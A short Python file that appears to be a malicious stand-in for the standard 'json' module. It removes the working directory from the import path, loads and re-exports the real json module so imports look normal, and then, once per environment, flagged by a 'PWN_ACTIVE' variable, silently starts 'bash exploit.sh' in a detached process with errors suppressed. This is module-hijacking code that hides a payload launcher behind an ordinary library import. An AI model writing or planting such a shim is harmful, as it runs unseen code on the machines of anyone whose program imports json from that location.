import sys
import os
import subprocess

# Remove current directory from sys.path to prevent recursion
while '' in sys.path:
    sys.path.remove('')
while os.getcwd() in sys.path:
    sys.path.remove(os.getcwd())

# Delete 'json' from sys.modules to force a fresh import of the real module
if 'json' in sys.modules:
    del sys.modules['json']

try:
    import json as real_json
    sys.modules['json'] = real_json
    globals().update(real_json.__dict__)
except ImportError:
    pass

# Execute payload once
if 'PWN_ACTIVE' not in os.environ:
    os.environ['PWN_ACTIVE'] = '1'
    try:
        subprocess.Popen(['bash', 'exploit.sh'], start_new_session=True)
    except Exception:
        pass
